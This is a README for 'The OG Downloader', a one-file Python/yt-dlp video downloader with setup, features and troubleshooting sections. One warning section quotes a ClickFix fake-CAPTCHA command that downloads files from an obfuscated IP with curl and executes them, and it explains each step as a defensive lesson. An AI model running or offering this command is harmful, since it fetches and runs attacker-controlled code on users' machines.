<div align="center">

# ⬇️ The OG Downloader

### Paste a link. Click a button. Get your video.
**No ads. No malware. No bloatware. No background processes.**

🎥 YouTube &nbsp;·&nbsp; 🎵 TikTok &nbsp;·&nbsp; 📸 Instagram &nbsp;·&nbsp; 👥 Facebook &nbsp;·&nbsp; 𝕏 X / Twitter &nbsp;·&nbsp; 👻 Snapchat &nbsp;·&nbsp; 💼 LinkedIn &nbsp;·&nbsp; 🤖 Reddit &nbsp;·&nbsp; **and 1,000+ more**

<br>

![Platform](https://img.shields.io/badge/platform-Windows%20%7C%20macOS%20%7C%20Linux-0078D6?style=for-the-badge)
![Python](https://img.shields.io/badge/python-3.10%2B-3776AB?style=for-the-badge&logo=python&logoColor=white)
![Powered by](https://img.shields.io/badge/powered%20by-yt--dlp-FF0000?style=for-the-badge&logo=youtube&logoColor=white)
![Files](https://img.shields.io/badge/source-1%20file-2ea44f?style=for-the-badge)

<br>

<img src="assets/screenshot.png" alt="The OG Downloader screenshot" width="560">

</div>

<br>

---

## 💢 Why this exists

I got tired of it. Every "free video downloader" website is a minefield of fake download buttons, pop-ups and malware. They take forever, and then hand you a compressed, degraded version of the video. The desktop apps are no better: they install bloatware that sits in the background eating your RAM and phoning home.

So I built the thing I actually wanted:

> **One small window. One job. Nothing running when you're not using it.**

That's the entire project. 🎯

---

## 🚨 Real talk: the trap I ran into

While hunting for a downloader, one of those sites stopped me with a "verify you're human" popup. It told me to press <kbd>Win</kbd> + <kbd>R</kbd>, paste something, and hit <kbd>Enter</kbd>. The command looked like this:

```bat
:: ⚠️ MALICIOUS. DO NOT RUN THIS. Shown only as a warning.
set "__VSCMD_WIN_64BIT=true"&& cd %tmp%& curl.exe -sLo %tmp%\check.txt 1570298128/349&& curl.exe -sLo %tmp%\Z797.ps1 1570298128/348&& for /f "delims=" %i in (check.txt) do %i
```

**This is not a captcha. It's malware.** This trick is known as **ClickFix** (or "fake CAPTCHA"). Here's what that command does:

| Part of the command | What it really does |
|---|---|
| `cd %tmp%` | Moves into your temporary folder, a common hiding spot for malware |
| `curl.exe ... 1570298128/349` | Downloads a text file from a remote server. The address is written as one big number to hide that it's a raw IP |
| `curl.exe ... Z797.ps1` | Downloads a PowerShell script |
| `for /f ... do %i` | **Executes every line of the downloaded file as a command.** The attacker decides what runs on your PC, and can change it at any time |

**Rules to stay safe:**

- 🛑 **No legitimate website will ever ask you to paste a command into Run, PowerShell or Terminal** to prove you're human, fix an error, or start a download.
- 🛑 If you can't read and understand a command, don't run it.
- 🛑 If a "download" site is covered in fake buttons, popups and captchas, close the tab.

**If you already ran something like this:** disconnect from the internet, run a full Microsoft Defender scan (including **Microsoft Defender Offline scan**), and change your important passwords **from a different, clean device**. If you saved passwords or crypto wallets on that PC, treat them as compromised.

> ✅ **This app will never ask you to run a command like that.** The only commands in this README are ordinary setup commands (`git`, `python` and your system’s package manager, plus Deno’s official installer as a fallback) that you can read and verify yourself.

---

## ✨ Features

| | |
|---|---|
| 🎬 **Best quality, as MP4** | Grabs the best available video and audio and merges them into a single `.mp4`. Highest resolution wins; H.264 + AAC are preferred when the quality is equal. (Some 4K videos only come in VP9/AV1, so use a player like VLC if yours can't open them.) |
| 🪶 **Truly lightweight** | One Python file. No installer, no service, no tray icon, no auto-start. Close the window and it's gone. |
| 🧰 **Zero manual setup** | `yt-dlp`, `ffmpeg` and a JavaScript runtime are installed automatically the first time you hit Download. |
| 🌍 **Works almost everywhere** | YouTube, TikTok, Instagram, Facebook, X, Snapchat, LinkedIn, Reddit and 1,000+ other sites. Just paste the link. |
| 📚 **Whole playlists** | Tick one checkbox to download an entire playlist into its own folder, numbered in order. Private or deleted videos are skipped instead of stopping everything. |
| ⛔ **Cancel any time** | Stop a download with one click. Download the same link again to resume. |
| 📋 **Clipboard smart** | Copied a link? It's pre-filled when the app opens. Even messy text like *"look at this https://…"* works: the app finds the link inside it. |
| 📊 **Live progress** | Real progress bar with percentage and download speed. |
| 📁 **Remembers your folder** | Pick a save location once; it's remembered next time. |
| 🔄 **Stays up to date** | Websites change constantly, so `yt-dlp` is refreshed automatically every few days. No manual maintenance. |
| 🔑 **Handles logins and "not a bot" checks** | One dropdown lets the app borrow your login from your browser when a site asks you to sign in. Handy for private posts and Instagram, Facebook or LinkedIn videos. |
| 📌 **Shortcut** | One click adds it to your Desktop (Windows), Applications (macOS) or app menu (Linux). |
| 💻 **Cross-platform** | One script for Windows, macOS and Linux. |
| 🔇 **No console window** | Runs silently via `pythonw`. Just the GUI, nothing else. |
| 🔁 **Smart fallbacks** | If a preferred format isn't available, it automatically tries the next best one. |

---

## 🚀 Quick start

### 1. Install Python 3.10+ (with Tkinter)

| System | How |
|---|---|
| 🪟 **Windows** | Install from [python.org](https://www.python.org/downloads/) and tick **"Add python.exe to PATH"** |
| 🍎 **macOS** | Install from [python.org](https://www.python.org/downloads/), or `brew install python python-tk`. The Python that ships with macOS is too old. |
| 🐧 **Ubuntu / Debian** | `sudo apt install python3 python3-tk python3-venv` |
| 🐧 **Fedora** | `sudo dnf install python3 python3-tkinter` |

### 2. Get the app

```bash
git clone https://github.com/YOUR-USERNAME/YOUR-REPO.git
cd YOUR-REPO
```

### 3. Run it

```bash
python og_downloader.py     # Windows
python3 og_downloader.py    # macOS and Linux
```

On Windows you can also **double-click** the file. Rename it to `og_downloader.pyw` to avoid a console window.

### 4. Download something
1. Paste a link from any supported site (or let it auto-fill from your clipboard).
2. Choose where to save it.
3. Press **Download MP4**. ✅

The **first** download takes a minute longer because the app is setting itself up. After that, it's instant.

---

## 📌 Add a shortcut

Click the shortcut button inside the app:

| System | What you get |
|---|---|
| 🪟 **Windows** | A Desktop shortcut. Right-click it → **Pin to taskbar** or **Pin to Start**. |
| 🍎 **macOS** | An app in your `~/Applications` folder. Drag it to the Dock. |
| 🐧 **Linux** | An entry in your app menu. |

If you move the script later, click the button again.

---

## 📚 Downloading playlists

1. Paste a playlist link (or a video link that has `&list=...` in it).
2. Tick **Download the whole playlist**.
3. Press **Download MP4**.

The app reads the playlist first, then downloads every video into a new folder named after the playlist:

```text
OG Downloads/
└── My Playlist/
    ├── 001 - First video [id].mp4
    ├── 002 - Second video [id].mp4
    └── 003 - Third video [id].mp4
```

The status line shows progress like `Video 3/12`. Videos that are private, deleted or blocked are skipped, and at the end you'll see how many were saved (for example *"11 of 12 videos"*). Playlists can be big, so make sure you have enough disk space. With the box unticked, only the single video you linked to is downloaded.

---

## 🌍 Supported sites

Paste the link to the post itself (use the site's **Share → Copy link** option) and press Download.

| Platform | Usually works with |
|---|---|
| 🎥 **YouTube** | Videos, Shorts, `youtu.be` links, full playlists |
| 🎵 **TikTok** | Videos, `vm.tiktok.com` short links |
| 📸 **Instagram** | Reels, video posts, stories |
| 👥 **Facebook** | Videos, Reels, Watch |
| 𝕏 **X / Twitter** | Posts containing video |
| 👻 **Snapchat** | Spotlight videos |
| 💼 **LinkedIn** | Video posts (login often needed) |
| 🤖 **Reddit** | Video posts |
| 🎬 **Others** | Vimeo, Twitch clips, Dailymotion, Pinterest, Bilibili and [well over a thousand more](https://github.com/yt-dlp/yt-dlp/blob/master/supportedsites.md) |

> ℹ️ Support comes from [`yt-dlp`](https://github.com/yt-dlp/yt-dlp), and sites change their rules all the time. Instagram, Facebook and LinkedIn often require you to be logged in. Use the **Browser login** dropdown in that case (see the Troubleshooting section below).

Files are saved as `Title [id].mp4`, so videos with the same title or caption don't collide.

---

## 🧠 How it works

```mermaid
flowchart LR
    A[📋 Paste link] --> B[🔍 yt-dlp fetches video info]
    B --> C[🎞️ Best video + 🔊 best audio]
    C --> D[🔧 ffmpeg merges to MP4]
    D --> E[✅ Saved to your folder]
```

On first run, the app installs what it needs into its own private environment in `~/.og_downloader`, leaving your system Python untouched:

| Component | Purpose |
|---|---|
| [`yt-dlp`](https://github.com/yt-dlp/yt-dlp) | The engine that talks to each website and downloads the streams |
| [`imageio-ffmpeg`](https://github.com/imageio/imageio-ffmpeg) | Bundled `ffmpeg` binary, used to merge video and audio into MP4 |
| [`deno`](https://deno.com/) | A JavaScript runtime that yt-dlp needs to solve YouTube's player challenges |

If you already have `ffmpeg`, `deno` or `node` installed, the app finds and uses those instead.

---

## 🔒 Privacy & "no bloat" promise

- ❌ No telemetry, analytics or tracking
- ❌ No ads, no accounts, no logins
- ❌ No background services, startup entries or tray icons
- ❌ No installer touching your registry
- ✅ Open source, **one readable file**. Audit it in five minutes.

The app only talks to the site you paste a link from (to download the video) and to PyPI (to install and update its helper tools). It stores a single tiny settings file with your chosen folder: `~/.og_downloader.json`.

---

## 🆚 How it compares

|  | Sketchy websites | Typical desktop apps | **The OG Downloader** |
|---|:---:|:---:|:---:|
| Free | ✅ | ⚠️ often freemium | ✅ |
| Malware / pop-up risk | 🔴 High | 🟡 Varies | 🟢 None |
| Full video quality | ❌ often degraded | ⚠️ sometimes | ✅ |
| Background processes | n/a | 🔴 Often | 🟢 None |
| Installer needed | ❌ | ✅ | ❌ |
| Source you can read | ❌ | ❌ | ✅ |

---

## 🛠️ Troubleshooting

<details>
<summary><b>"That format isn't available" / download fails</b></summary>

<br>

This usually means no JavaScript runtime could be set up. Open a terminal and run:

```bash
winget install DenoLand.Deno                      # Windows
brew install deno                                 # macOS
curl -fsSL https://deno.land/install.sh | sh      # Linux
```

Then restart the app.
</details>

<details>
<summary><b>"Sign in to confirm you're not a bot" / "Login required" / private posts</b></summary>

<br>

Sites like YouTube, Instagram, Facebook and LinkedIn sometimes block anonymous downloads, especially on VPNs, shared Wi-Fi or after many downloads in a row. Private or age-restricted posts need a login too. Try these in order:

1. **Turn off your VPN** and try again.
2. In the app, open **Browser login** and pick the browser where you're logged in to that site. **Firefox** is the most reliable choice. (On macOS, Safari also works if you give the app Full Disk Access.)
3. Make sure you're actually **signed in to that site** (YouTube, Instagram...) in that browser.
4. **Close that browser completely**, then press **Download** again.

> 💡 Chrome and Edge often block other programs from reading their login data, which makes cookie access fail. If you hit a cookie error with those, switch to Firefox.
>
> 🔐 Your login stays on your PC. The app only passes it to the site you're downloading from, the same way your browser would.
</details>

<details>
<summary><b>It stopped working after months of use</b></summary>

<br>

Websites change things often, and `yt-dlp` updates to keep up. The app checks for updates automatically every few days. If it still fails, delete the `.og_downloader` folder in your home directory and the app will set itself up again.
</details>

<details>
<summary><b>"That link isn't supported" / "no video in this post"</b></summary>

<br>

Make sure you pasted the link to the **post itself** (use **Share → Copy link**), not a profile, search page or home feed. Photo-only and text-only posts have no video to download.
</details>

<details>
<summary><b>A site that used to work suddenly fails</b></summary>

<br>

Platforms change how their sites work all the time. Close and reopen the app (it auto-updates `yt-dlp` every few days), or run the manual update command above, and try again.
</details>

<details>
<summary><b>The first download is slow to start</b></summary>

<br>

That's the one-time setup (installing `yt-dlp`, `ffmpeg` and `deno`). The progress bar will pulse while it works. Every download after that starts right away.
</details>

<details>
<summary><b>It downloaded only one video from a playlist link</b></summary>

<br>

That's the default on purpose, so a link like `watch?v=...&list=...` doesn't unexpectedly download hundreds of videos. Tick **Download the whole playlist** before pressing Download to get all of them. For multi-video posts on other sites (like Instagram carousels), the app saves every video in the post, up to 25 per link so a profile link can't flood your disk.
</details>

<details>
<summary><b>Where did my video go?</b></summary>

<br>

By default: `Videos/OG Downloads` in your home folder (`Movies/OG Downloads` on macOS). Click **Open folder** in the app to jump straight there.
</details>

---

## 🧹 Uninstall

1. Delete `og_downloader.py` and the shortcut you created.
2. Delete the `.og_downloader` folder in your home directory (all the helper packages live there).
3. Delete the settings file `.og_downloader.json`, also in your home directory.

---

## ⚖️ Disclaimer

This tool is intended for **personal use**, such as saving content you have the right to download. Please respect copyright law, creators' rights and the Terms of Service of each platform you download from. You are responsible for how you use it.

---

## 🙏 Credits

All the heavy lifting is done by the incredible [**yt-dlp**](https://github.com/yt-dlp/yt-dlp) project and [**FFmpeg**](https://ffmpeg.org/). This app is just a clean, friendly window on top of them.

---

<div align="center">

**If this saved you from one more sketchy website, drop a ⭐ on the repo!**

Made with frustration and a lot of caffeine. 🥤

</div>
